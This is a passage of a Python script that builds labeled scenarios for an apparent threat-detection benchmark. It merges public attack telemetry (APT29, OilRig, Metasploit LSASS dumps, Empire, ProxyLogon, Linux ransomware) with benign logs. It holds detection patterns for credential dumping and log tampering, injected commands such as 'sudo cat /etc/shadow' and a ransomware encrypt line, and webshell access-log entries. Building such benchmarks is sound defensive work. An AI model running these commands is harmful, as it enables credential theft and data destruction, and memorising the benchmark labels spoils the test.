        BENCH_DEV_DIR / "dev-01-apt29-eval-day1",
        "dev-01-apt29-eval-day1",
        "dev",
        "MITRE ATT&CK Evaluations Round 2 (APT29 Day 1) real Sysmon/Security/Zeek + OilRig clean eCAR",
    )
    recs = pool.apt29_all_records()

    def drop_fn(obj: dict[str, Any]) -> bool:
        ts_s = str(obj.get("TimeCreated") or obj.get("@timestamp") or "")
        if ts_s >= "2020-05-02T03:18:30":
            return True
        host = str(obj.get("Hostname") or "").upper()
        cmd = str(obj.get("CommandLine") or "").strip().lower()
        return host.startswith("NEWYORK") and cmd in ('"cmd"', "cmd")

    def tag_fn(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        host = str(obj.get("Hostname") or "").upper()
        img = str(obj.get("Image") or obj.get("NewProcessName") or obj.get("SourceImage") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        tgt = str(obj.get("TargetImage") or obj.get("ServiceFileName") or obj.get("RelativeTargetName") or "").lower()
        ga = str(obj.get("GrantedAccess") or "").lower()
        if eid in ("1", "4688") and "3aka3.scr" in (img + cmd) and "sdelete" not in img:
            return ("rtlo_exec", ["TA0002", "TA0005"])
        if eid in ("1", "4688") and "sdclt.exe" in img and "scranton" in host.lower():
            return ("sdclt_uac", ["TA0004"])
        if eid in ("1", "4688") and "system.drawing.bitmap" in cmd:
            return ("stego_ps", ["TA0002", "TA0005"])
        if eid == "4697" and "javamtsup.exe" in tgt:
            return ("persist_svc", ["TA0003"])
        if eid == "8" and "powershell" in img and "lsass.exe" in tgt:
            return ("lsass_cred", ["TA0006", "TA0005"])
        if eid == "10" and "powershell" in img and "lsass.exe" in tgt and ga in ("0x1010", "0x1410", "0x143a", "0x1fffff", "0x1038", "0x1438", "0x1f3fff"):
            return ("lsass_cred", ["TA0006"])
        if eid in ("1", "4688") and "davclnt.dll,davsetcookie" in cmd:
            return ("webdav_c2", ["TA0011"])
        if eid in ("1", "4688") and "psexec64.exe" in img and "nashua" in cmd:
            return ("psexec_lateral", ["TA0008"])
        if eid == "5145" and "nashua" in host.lower() and ("temp\\python.exe" in tgt or "psexesvc" in tgt):
            return ("psexec_lateral", ["TA0008"])
        if eid == "4697" and "psexesvc.exe" in tgt and "nashua" in host.lower():
            return ("psexec_lateral", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and "nashua" in host.lower() and "c:\\windows\\temp\\python.exe" in img:
            return ("psexec_lateral", ["TA0002", "TA0008"])
        if eid in ("1", "4688") and "rar.exe" in img and "working.zip" in cmd:
            return ("rar_collect", ["TA0009"])
        if eid in ("1", "4688") and "sdelete64.exe" in img:
            return ("sdelete_evasion", ["TA0005"])
        return None

    bg_cap: dict[tuple[str, str], int] = defaultdict(int)
    rec_seq = 0
    for obj in recs:
        if drop_fn(obj):
            continue
        rec_seq += 1
        conv = otrf_obj_to_xml(obj, record_id=rec_seq)
        if conv is None:
            continue
        host, stream, _, xml_s = conv
        label = tag_fn(obj)
        rel_fp = f"data/{host}/{stream}"
        if label is not None:
            w.add(rel_fp, xml_s, step=label[0], tactics=label[1])
        else:
            if bg_cap[(host, stream)] < 14000:
                w.add(rel_fp, xml_s)
                bg_cap[(host, stream)] += 1

    for zname in ("NASHUA-zeek_logs.zip", "SCRANTON-zeek_logs.zip"):
        streams = load_otrf_zeek_zip(zname)
        for fname, items in streams.items():
            w.add_bulk(
                f"data/SENSOR-DMEVALS/{fname}",
                [json.dumps(it, ensure_ascii=False, separators=(",", ":")) for it in items],
            )
    w.add_bulk(
        "data/UTICA.dmevals.local/ecar.json",
        pool.oilrig_clean_slice(0, 18000, host_name="UTICA.dmevals.local", target_base_ts=1588388000.0),
    )
    return w.finalize()


def build_dev_02_oilrig(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-02-oilrig-ecar-exfil",
        "dev-02-oilrig-ecar-exfil",
        "dev",
        "Research APT OilRig real native eCAR attack chain + clean OilRig/DAPT/Win-APT backgrounds",
    )
    src = EXTERNAL_SCENARIOS / "research-apt-oilrig-first-200000" / "data" / "localhost" / "ecar.json"
    child_pids: set[int] = set()
    base_ts = 1710265026.0
    host = "FIN-WKS-07.oilrig.local"
    with src.open("r", encoding="utf-8") as f:
        for idx, raw in enumerate(f, 1):
            if idx > 82000:
                break
            obj = json.loads(raw)
            obj["hostname"] = host
            props = obj.get("properties") or {}
            if "command_line" in props and isinstance(props["command_line"], str):
                props["command_line"] = sanitize_text(props["command_line"])
            pid = obj.get("pid")
            ppid = obj.get("ppid")
            is_proc_create = obj.get("object") == "PROCESS" and obj.get("action") == "CREATE"
            step: str | None = None
            tactics: list[str] | None = None
            if is_proc_create and idx <= 42000 and (
                ppid == 36252 or pid == 36252 or (isinstance(ppid, int) and ppid in child_pids)
            ):
                if isinstance(pid, int):
                    child_pids.add(pid)
                cl = str(props.get("command_line") or "").lower()
                if "plink.exe" in cl and "invoke-webrequest" in cl:
                    step, tactics = "tool_transfer", ["TA0011", "TA0002"]
                elif "plink.exe" in cl and "-ssh" in cl:
                    step, tactics = "ssh_tunnel", ["TA0011"]
                elif "curl" in cl and "exfil.txt" in cl:
                    step, tactics = "web_exfil", ["TA0010"]
                elif "attrib" in cl and "+h" in cl:
                    step, tactics = "hide_artifact", ["TA0005"]
                elif "b.exe" in cl or "username.vbs" in cl:
                    step, tactics = "payload_exec", ["TA0002"]
                elif "net " in cl and ("domain" in cl or "administrators" in cl):
                    step, tactics = "domain_recon", ["TA0007"]
                else:
                    step, tactics = "host_collect", ["TA0007", "TA0009"]
            line = json.dumps(obj, ensure_ascii=False, separators=(",", ":"))
            w.add(f"data/{host}/ecar.json", line, step=step, tactics=tactics)

    w.add_bulk("data/SENSOR-OILRIG/conn.json", pool.zeek_benign_slice("dapt2020-public-thursday", 9000, target_base_ts=base_ts))
    sm, sc = pool.winapt_benign_xml(host_name="FIN-FS-01.oilrig.local", target_base_ts=base_ts)
    w.add_bulk("data/FIN-FS-01.oilrig.local/windows_event_sysmon.xml", sm)
    w.add_bulk("data/FIN-FS-01.oilrig.local/windows_event_security.xml", sc)
    return w.finalize()


def build_dev_03_msf_comsvcs(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-03-msf-comsvcs-lsass",
        "dev-03-msf-comsvcs-lsass",
        "dev",
        "OTRF LSASS Campaign 03 (Metasploit + getsystem + svchost injection + comsvcs MiniDump + Zeek)",
    )

    def drop_fn(obj: dict[str, Any]) -> bool:
        ts_s = str(obj.get("TimeCreated") or obj.get("@timestamp") or "")
        return ts_s >= "2023-08-18T09:02:50"

    def tag_fn(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or obj.get("SourceImage") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        tgt = str(obj.get("TargetImage") or obj.get("ServiceFileName") or obj.get("ImageLoaded") or "").lower()
        ga = str(obj.get("GrantedAccess") or "").lower()
        if eid in ("1", "4688") and "winx64_payload.exe" in img:
            return ("payload_exec", ["TA0002"])
        if eid in ("1", "4688") and "winx64_payload.exe" in pimg and "cmd.exe" in img:
            return ("payload_exec", ["TA0002"])
        if eid in ("1", "4688") and ("systeminfo" in img or "whoami" in img or ("tasklist" in img and "nt authority\\system" in cmd)):
            return ("host_recon", ["TA0007"])
        if eid == "4697" and "qfhaer.dll" in tgt:
            return ("getsystem_svc", ["TA0004", "TA0003"])
        if eid in ("1", "4688") and "qfhaer.dll" in cmd:
            return ("getsystem_svc", ["TA0004", "TA0002"])
        if eid == "7" and "qfhaer.dll" in tgt:
            return ("getsystem_svc", ["TA0004", "TA0005"])
        if eid == "8" and "winx64_payload.exe" in img and "svchost.exe" in tgt:
            return ("proc_inject", ["TA0005"])
        if eid in ("1", "4688") and "comsvcs.dll" in cmd and "minidump" in cmd:
            return ("comsvcs_lsass", ["TA0006"])
        if eid == "10" and "lsass.exe" in tgt and ("rundll32.exe" in img or "winx64_payload.exe" in img) and ga in ("0x1010", "0x1410", "0x143a", "0x1fffff"):
            return ("comsvcs_lsass", ["TA0006"])
        return None

    emit_otrf_archive(
        w,
        "metasploit_comsvcs_lsass_memory_dump.zip",
        tag_fn=tag_fn,
        drop_fn=drop_fn,
        max_bg_per_stream=35000,
    )
    zstreams = load_otrf_zeek_zip("metasploit_comsvcs_lsass_memory_dump_zeek_logs.zip")
    for fname, items in zstreams.items():
        for it in items:
            is_pe_drop = fname in ("http.json", "files.json") and str(it.get("id.resp_h") or it.get("tx_hosts") or "").find("10.0.5.13") >= 0
            if is_pe_drop:
                w.add(
                    f"data/SENSOR-PANDALAB/{fname}",
                    json.dumps(it, ensure_ascii=False, separators=(",", ":")),
                    step="payload_exec",
                    tactics=["TA0011"],
                )
            else:
                w.add(f"data/SENSOR-PANDALAB/{fname}", json.dumps(it, ensure_ascii=False, separators=(",", ":")))
    w.add_bulk(
        "data/PRD01.pandalab.com/ecar.json",
        pool.oilrig_clean_slice(18000, 18000, host_name="PRD01.pandalab.com", target_base_ts=1692348900.0),
    )
    return w.finalize()


def build_dev_04_empire_dcsync_wmi(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-04-empire-dcsync-wmi",
        "dev-04-empire-dcsync-wmi",
        "dev",
        "OTRF Empire real VBS launcher + Fodhelper UAC bypass + WMI lateral + DCSync 4662 + Schtasks 4698",
    )
    base_ts = 1715000000.0
    hmap = {
        "WORKSTATION5": "WORKSTATION5.theshire.local",
        "WORKSTATION6": "WORKSTATION6.theshire.local",
        "MORDORDC": "MORDORDC.theshire.local",
    }

    def tag_vbs(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        cmd = str(obj.get("CommandLine") or "").lower()
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        if eid in ("1", "4688") and ("launcher.vbs" in cmd or ("powershell" in img and "-enc" in cmd)):
            return ("vbs_exec", ["TA0002"])
        if eid in ("1", "4688") and "whoami.exe" in img:
            return ("init_recon", ["TA0007"])
        return None

    def tag_uac(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        cmd = str(obj.get("CommandLine") or "").lower()
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        tgt = str(obj.get("TargetObject") or "").lower()
        if eid in ("12", "13") and "ms-settings\\shell\\open\\command" in tgt:
            return ("uac_fodhelper", ["TA0004"])
        if eid in ("1", "4688") and ("fodhelper.exe" in img or "fodhelper.exe" in pimg):
            return ("uac_fodhelper", ["TA0004"])
        if eid in ("1", "4688") and "powershell" in img and "-enc" in cmd:
            return ("uac_fodhelper", ["TA0002", "TA0004"])
        if eid in ("1", "4688") and "whoami.exe" in img:
            return ("init_recon", ["TA0007"])
        return None

    def tag_wmi(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        pimg = str(obj.get("ParentImage") or obj.get("ParentProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "wmiprvse.exe" in pimg and "powershell" in img and "-enc" in cmd:
            return ("wmi_lateral", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and "powershell" in img and "-enc" in cmd:
            return ("wmi_lateral", ["TA0008", "TA0002"])
        if eid in ("1", "4688") and "whoami.exe" in img:
            return ("wmi_lateral", ["TA0007"])
        return None

    def tag_dcsync(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        props = str(obj.get("Properties") or "").lower()
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        if eid == "4662" and ("1131f6aa" in props or "1131f6ad" in props):
            return ("dcsync_dc", ["TA0006"])
        if eid in ("1", "4688") and "whoami.exe" in img:
            return ("init_recon", ["TA0007"])
        return None

    def tag_schtask(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        cmd = str(obj.get("CommandLine") or "").lower()
        tn = str(obj.get("TaskName") or "").lower()
        if eid in ("1", "4688") and "schtasks" in cmd and "/create" in cmd:
            return ("schtask_persist", ["TA0003"])
        if eid == "4698" and ("mordorschtask" in tn or "wintelemetrysync" in tn):
            return ("schtask_persist", ["TA0003"])
        return None

    emit_otrf_archive(w, "empire_launcher_vbs.zip", tag_fn=tag_vbs, host_map=hmap, target_base_ts=base_ts, max_bg_per_stream=2000)
    emit_otrf_archive(w, "empire_uac_shellapi_fodhelper.zip", tag_fn=tag_uac, host_map=hmap, target_base_ts=base_ts + 420, max_bg_per_stream=3000)
    emit_otrf_archive(w, "empire_wmi_dcerpc_wmi_IWbemServices_ExecMethod.zip", tag_fn=tag_wmi, host_map=hmap, target_base_ts=base_ts + 960, max_bg_per_stream=3500)
    emit_otrf_archive(w, "empire_dcsync_dcerpc_drsuapi_DsGetNCChanges.zip", tag_fn=tag_dcsync, host_map=hmap, target_base_ts=base_ts + 1500, max_bg_per_stream=2000)
    emit_otrf_archive(w, "empire_schtasks_creation_standard_user.zip", tag_fn=tag_schtask, host_map=hmap, target_base_ts=base_ts + 2100, max_bg_per_stream=1500)

    w.add_bulk(
        "data/WORKSTATION5.theshire.local/ecar.json",
        pool.oilrig_clean_slice(36000, 22000, host_name="WORKSTATION5.theshire.local", target_base_ts=base_ts),
    )
    w.add_bulk("data/SENSOR-SHIRE/conn.json", pool.zeek_benign_slice("uwf-zeekdata22-0af89d10", 12000, target_base_ts=base_ts))
    return w.finalize()


def build_dev_05_impair_vs_stealth(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-05-impair-vs-stealth",
        "dev-05-impair-vs-stealth",
        "dev",
        "OTRF auditpol+4719 + wevtutil set-log (TA0112) vs CreateRemoteThread DLL injection + InstallUtil (TA0005)",
    )
    base_ts = 1716000000.0
    hmap = {
        "pedro-computer": "SEC-WKS-01.corp.local",
        "DESKTOP-CQF82L6": "SEC-WKS-01.corp.local",
        "WORKSTATION5": "SEC-WKS-02.corp.local",
        "WORKSTATION5.mordor.local": "SEC-WKS-02.corp.local",
        "WORKSTATION5.theshire.local": "SEC-WKS-02.corp.local",
        "WORKSTATION6.mordor.local": "SEC-WKS-03.corp.local",
        "WORKSTATION6.theshire.local": "SEC-WKS-03.corp.local",
        "MORDORDC.mordor.local": "DC-CORP-01.corp.local",
        "MORDORDC.theshire.local": "DC-CORP-01.corp.local",
    }

    def tag_auditpol(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "payload.exe" in img:
            return ("loader_exec", ["TA0002"])
        if eid in ("1", "4688") and "auditpol.exe" in img and ("disable" in cmd or "/clear" in cmd or "/remove" in cmd):
            return ("auditpol_impair", ["TA0112"])
        if eid == "4719":
            return ("auditpol_impair", ["TA0112"])
        return None

    def tag_wevtutil(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "payload.exe" in img:
            return ("loader_exec", ["TA0002"])
        if eid in ("1", "4688") and "wevtutil.exe" in img and ("set-log" in cmd or "get-log" in cmd):
            return ("wevtutil_impair", ["TA0112"])
        return None

    def tag_dllinj(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("SourceImage") or "").lower()
        tgt = str(obj.get("TargetImage") or "").lower()
        if eid == "8" and "powershell" in img and "notepad.exe" in tgt:
            return ("dll_inject_stealth", ["TA0005"])
        return None

    def tag_installutil(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "installutil.exe" in cmd and "grunthttp.dll" in cmd:
            return ("installutil_stealth", ["TA0005", "TA0002"])
        return None

    emit_otrf_archive(w, "auditpol_system_user_auditpolicy_modification.zip", tag_fn=tag_auditpol, host_map=hmap, target_base_ts=base_ts, max_bg_per_stream=10000)
    emit_otrf_archive(w, "cmd_wevtutil_modify_security_eventlog_path.zip", tag_fn=tag_wevtutil, host_map=hmap, target_base_ts=base_ts + 400, max_bg_per_stream=12000)
    emit_otrf_archive(w, "empire_dllinjection_LoadLibrary_CreateRemoteThread.zip", tag_fn=tag_dllinj, host_map=hmap, target_base_ts=base_ts + 900, max_bg_per_stream=6000)
    emit_otrf_archive(w, "covenant_installutil.zip", tag_fn=tag_installutil, host_map=hmap, target_base_ts=base_ts + 1300, max_bg_per_stream=2000)

    w.add_bulk(
        "data/SEC-WKS-01.corp.local/ecar.json",
        pool.oilrig_clean_slice(58000, 18000, host_name="SEC-WKS-01.corp.local", target_base_ts=base_ts),
    )
    w.add_bulk("data/SENSOR-CORP/conn.json", pool.zeek_benign_slice("dapt2020-public-tuesday", 10000, target_base_ts=base_ts))
    return w.finalize()


def build_dev_06_proxylogon(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-06-proxylogon-webshell",
        "dev-06-proxylogon-webshell",
        "dev",
        "OTRF Exchange ProxyLogon SSRF->RCE + Empire Run-key persistence + Esentutl SAM dump",
    )
    base_ts = 1615685970.0
    hmap = {
        "MXS01.azsentinel.local": "MXS01.azsentinel.local",
        "WORKSTATION5": "MXS01.azsentinel.local",
        "WORKSTATION5.mordor.local": "MXS01.azsentinel.local",
        "MORDORDC.mordor.local": "DC01.azsentinel.local",
        "WORKSTATION6.mordor.local": "WKS02.azsentinel.local",
    }

    def tag_proxylogon(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "public-poc.py" in cmd:
            return ("proxylogon_exploit", ["TA0001", "TA0002"])
        if eid in ("1", "4688") and ("cmd /c whoami" in cmd or img.endswith("\\whoami.exe")):
            return ("webshell_recon", ["TA0002", "TA0007"])
        return None

    def tag_runkey(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        tgt = str(obj.get("TargetObject") or "").lower()
        if eid == "13" and "\\currentversion\\run\\updater" in tgt:
            return ("runkey_persist", ["TA0003"])
        return None

    def tag_sam(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "esentutl.exe" in img and "sam" in cmd:
            return ("sam_esentutl", ["TA0006"])
        return None

    emit_otrf_archive(w, "proxylogon_ssrf_rce_poc.zip", tag_fn=tag_proxylogon, host_map=hmap, max_bg_per_stream=10000)
    emit_otrf_archive(w, "empire_persistence_registry_modification_run_keys_elevated_user.zip", tag_fn=tag_runkey, host_map=hmap, target_base_ts=base_ts + 240, max_bg_per_stream=1000)
    emit_otrf_archive(w, "cmd_sam_copy_esentutl.zip", tag_fn=tag_sam, drop_fn=_is_lab_setup_1102, host_map=hmap, target_base_ts=base_ts + 420, max_bg_per_stream=1000)

    _, web_bg = load_cyberclear_linux_bg(base_ts - 600)
    w.add_bulk("data/MXS01.azsentinel.local/web_access.log", web_bg[:250])
    w.add(
        "data/MXS01.azsentinel.local/web_access.log",
        f'185.220.101.44 - - [{fmt_clf_ts(base_ts + 40)}] "POST /ecp/y.js HTTP/1.1" 200 1842 "-" "Mozilla/5.0 (compatible; ExchangeProbe/1.0)"',
        step="proxylogon_exploit",
        tactics=["TA0001"],
    )
    w.add(
        "data/MXS01.azsentinel.local/web_access.log",
        f'185.220.101.44 - - [{fmt_clf_ts(base_ts + 43)}] "POST /owa/auth/x.js HTTP/1.1" 200 412 "-" "Mozilla/5.0 (compatible; ExchangeProbe/1.0)"',
        step="proxylogon_exploit",
        tactics=["TA0001"],
    )
    w.add(
        "data/MXS01.azsentinel.local/web_access.log",
        f'185.220.101.44 - - [{fmt_clf_ts(base_ts + 45)}] "POST /aspnet_client/system_web/shell_diag.aspx HTTP/1.1" 200 94 "-" "Mozilla/5.0"',
        step="webshell_recon",
        tactics=["TA0003", "TA0002"],
    )
    w.add_bulk("data/MXS01.azsentinel.local/web_access.log", web_bg[250:])

    w.add_bulk(
        "data/MXS01.azsentinel.local/ecar.json",
        pool.oilrig_clean_slice(76000, 22000, host_name="MXS01.azsentinel.local", target_base_ts=base_ts),
    )
    w.add_bulk("data/SENSOR-MXS/conn.json", pool.zeek_benign_slice("dapt2020-public-wednesday", 8500, target_base_ts=base_ts))
    return w.finalize()


def build_dev_07_cyberclear_linux_web(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-07-cyberclear-linux-web-privesc",
        "dev-07-cyberclear-linux-web-privesc",
        "dev",
        "CyberClear real Linux Nikto TA0043 + Python PTY + logrotten/linpeas + sudo /etc/shadow + rm PwnKit cleanup",
    )
    base_ts = 1758116000.0
    host = "videoserver.lab.local"
    syslogs, web_bg = load_cyberclear_linux_bg(base_ts)
    w.add_bulk(f"data/{host}/syslog.log", syslogs)
    w.add_bulk(f"data/{host}/web_access.log", web_bg[:200])

    nikto_p = EXTERNAL_SCENARIOS / "cyberclear-sample-006" / "data" / "videoserver" / "access.log.1.log"
    nikto_lines = nikto_p.read_text(encoding="utf-8", errors="replace").splitlines()[:12]
    for ln in nikto_lines:
        w.add(f"data/{host}/web_access.log", ln, step="nikto_recon", tactics=["TA0043"])
    w.add_bulk(f"data/{host}/web_access.log", web_bg[200:])

    for idx, ev in enumerate(extract_cyberclear_execves("cyberclear-sample-017")):
        ts = base_ts + 900 + idx * 12
        cl = ev["cmd"]
        low = cl.lower()
        if "pty.spawn" in low or low == "/bin/bash" or "stty rows" in low:
            step, tas = "pty_shell", ["TA0002"]
        elif "logrotten" in low or "linpeas" in low:
            step, tas = "privesc_prep", ["TA0004", "TA0007"]
        else:
            step, tas = None, None
        w.add(
            f"data/{host}/ecar.json",
            make_linux_ecar(ts=ts, host=host, user=ev["user"], pid=ev["pid"], ppid=ev["ppid"], image=ev["image"], cmd=cl),
            step=step,
            tactics=tas,
        )

    w.add_bash_entry(
        f"data/{host}/bash_history/webadmin.bash_history",
        base_ts + 1150,
        "sudo cat /etc/shadow",
        step="shadow_cred",
        tactics=["TA0006", "TA0004"],
    )
    for idx, ev in enumerate(extract_cyberclear_execves("cyberclear-sample-003")):
        if "shadow" in ev["cmd"].lower():
            w.add(
                f"data/{host}/ecar.json",
                make_linux_ecar(
                    ts=base_ts + 1150 + idx,
                    host=host,
                    user=ev["user"],
                    pid=ev["pid"],
                    ppid=ev["ppid"],
                    image=ev["image"],
                    cmd=ev["cmd"],
                ),
                step="shadow_cred",
                tactics=["TA0006", "TA0004"],
            )
    s3_auth = EXTERNAL_SCENARIOS / "cyberclear-sample-003" / "data" / "videoserver" / "auth.log"
    for line in s3_auth.read_text(encoding="utf-8", errors="replace").splitlines():
        if "shadow" in line.lower():
            w.add(f"data/{host}/syslog.log", line.strip(), step="shadow_cred", tactics=["TA0006", "TA0004"])

    for idx, ev in enumerate(extract_cyberclear_execves("cyberclear-sample-013")):
        low = ev["cmd"].lower()
        if "pwnkit" in low or "linpeas" in low or "readme.txt" in low:
            w.add(
                f"data/{host}/ecar.json",
                make_linux_ecar(
                    ts=base_ts + 1400 + idx * 10,
                    host=host,
                    user=ev["user"],
                    pid=ev["pid"],
                    ppid=ev["ppid"],
                    image=ev["image"],
                    cmd=ev["cmd"],
                ),
                step="cleanup_evasion",
                tactics=["TA0005"],
            )

    for i in range(60):
        w.add_bash_entry(
            f"data/{host}/bash_history/ops.bash_history",
            base_ts + i * 60,
            ["ls -la /var/www/html", "systemctl status apache2", "df -h", "uptime", "journalctl -n 20"][i % 5],
        )

    sm, sc = pool.winapt_benign_xml(host_name="WIN-PEER-01.lab.local", target_base_ts=base_ts)
    w.add_bulk("data/WIN-PEER-01.lab.local/windows_event_sysmon.xml", sm)
    w.add_bulk("data/WIN-PEER-01.lab.local/windows_event_security.xml", sc)
    w.add_bulk(
        "data/WIN-PEER-01.lab.local/ecar.json",
        pool.oilrig_clean_slice(98000, 18000, host_name="WIN-PEER-01.lab.local", target_base_ts=base_ts),
    )
    w.add_bulk("data/SENSOR-LAB/conn.json", pool.zeek_benign_slice("dapt2020-public-tuesday", 12000, target_base_ts=base_ts))
    return w.finalize()


def build_dev_08_cyberclear_linux_ransom(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-08-cyberclear-linux-ssh-ransom",
        "dev-08-cyberclear-linux-ssh-ransom",
        "dev",
        "CyberClear real SSH brute-force->login + systemd auditf.service + promiscuous sniff + Linux ransomware /opt/donotcry (TA0040)",
    )
    base_ts = 1765535000.0
    host_repo = "reposerver.lab.local"
    host_fw = "inetfw.lab.local"
    host_share = "linuxshare.lab.local"

    syslogs, _ = load_cyberclear_linux_bg(base_ts)
    w.add_bulk(f"data/{host_repo}/syslog.log", syslogs[:300])

    s11_auth = EXTERNAL_SCENARIOS / "cyberclear-sample-011" / "data" / "reposerver" / "auth.log"
    failed_count = 0
    for line in s11_auth.read_text(encoding="utf-8", errors="replace").splitlines():
        line = line.strip()
        if "Failed password for john from 192.42.1.174" in line and failed_count < 8:
            w.add(f"data/{host_repo}/syslog.log", line, step="ssh_brute", tactics=["TA0006"])
            failed_count += 1
        elif "Accepted password for john from 192.42.1.174" in line:
            w.add(f"data/{host_repo}/syslog.log", line, step="ssh_login", tactics=["TA0001"])
    w.add_bulk(f"data/{host_repo}/syslog.log", syslogs[300:])

    for idx, ev in enumerate(extract_cyberclear_execves("cyberclear-sample-015")):
        cl = ev["cmd"]
        low = cl.lower()
        if any(k in low for k in ("auditf.service", "/usr/bin/auditf", "systemctl daemon-reload")):
            w.add(
                f"data/{host_fw}/ecar.json",
                make_linux_ecar(
                    ts=base_ts + 1200 + idx * 5,
                    host=host_fw,
                    user=ev["user"],
                    pid=ev["pid"],
                    ppid=ev["ppid"],
                    image=ev["image"],
                    cmd=cl,
                ),
                step="systemd_persist",
                tactics=["TA0003"],
            )
    s15_kern = EXTERNAL_SCENARIOS / "cyberclear-sample-015" / "data" / "inetfw" / "kern.log"
    for line in s15_kern.read_text(encoding="utf-8", errors="replace").splitlines():
        if "promiscuous" in line.lower():
            w.add(f"data/{host_fw}/syslog.log", line.strip(), step="net_sniff", tactics=["TA0009"])

    for idx, ev in enumerate(extract_cyberclear_execves("cyberclear-sample-007")):
        if "donotcry" in ev["cmd"].lower():
            w.add(
                f"data/{host_share}/ecar.json",
                make_linux_ecar(
                    ts=base_ts + 1800 + idx,
                    host=host_share,
                    user=ev["user"],
                    pid=ev["pid"],
                    ppid=ev["ppid"],
                    image=ev["image"],
                    cmd=ev["cmd"],
                ),
                step="linux_ransom",
                tactics=["TA0040", "TA0005"],
            )
    w.add_bash_entry(
        f"data/{host_share}/bash_history/root.bash_history",
        base_ts + 1800,
        "/lib64/ld-linux-x86-64.so.2 /opt/donotcry encrypt /media/data/Images",
        step="linux_ransom",
        tactics=["TA0040"],
    )

    sm, sc = pool.cyberclear_win_xml("cyberclear-sample-018", host_name="WIN-JUMP-01.lab.local", target_base_ts=base_ts, keep_fp_traps=False)
    w.add_bulk("data/WIN-JUMP-01.lab.local/windows_event_sysmon.xml", sm)
    w.add_bulk("data/WIN-JUMP-01.lab.local/windows_event_security.xml", sc)
    w.add_bulk(
        "data/WIN-JUMP-01.lab.local/ecar.json",
        pool.oilrig_clean_slice(116000, 18000, host_name="WIN-JUMP-01.lab.local", target_base_ts=base_ts),
    )
    w.add_bulk("data/SENSOR-LAB02/conn.json", pool.zeek_benign_slice("uwf-zeekdata22-0af89d10", 12000, target_base_ts=base_ts))
    return w.finalize()


def build_dev_09_covenant_winrm_wmi(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_DEV_DIR / "dev-09-covenant-winrm-wmi-persist",
        "dev-09-covenant-winrm-wmi-persist",
        "dev",
        "OTRF Covenant PSRemoting WinRM + remote WMI EventSubscription (Sysmon 19/20/21 + scrcons) + ntdsutil IFM NTDS.dit",
    )
    base_ts = 1717500000.0
    hmap = {
        "HR001.shire.com": "HR001.shire.com",
        "HFDC01.shire.com": "DC01.shire.com",
        "IT001.shire.com": "IT001.shire.com",
        "ACCT001.shire.com": "ACCT001.shire.com",
        "WORKSTATION5.theshire.local": "IT001.shire.com",
        "WORKSTATION6.theshire.local": "HR001.shire.com",
        "MORDORDC.theshire.local": "DC01.shire.com",
        "DC01.pandalab.com": "DC01.shire.com",
    }

    def tag_winrm(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
        eid = str(obj.get("EventID") or "")
        img = str(obj.get("Image") or obj.get("NewProcessName") or "").lower()
        cmd = str(obj.get("CommandLine") or "").lower()
        if eid in ("1", "4688") and "powershell.exe" in img and "memorystream" in cmd:
            return ("winrm_grunt", ["TA0008", "TA0002"])
        return None

    def tag_wmi_sub(obj: dict[str, Any]) -> tuple[str, list[str]] | None:
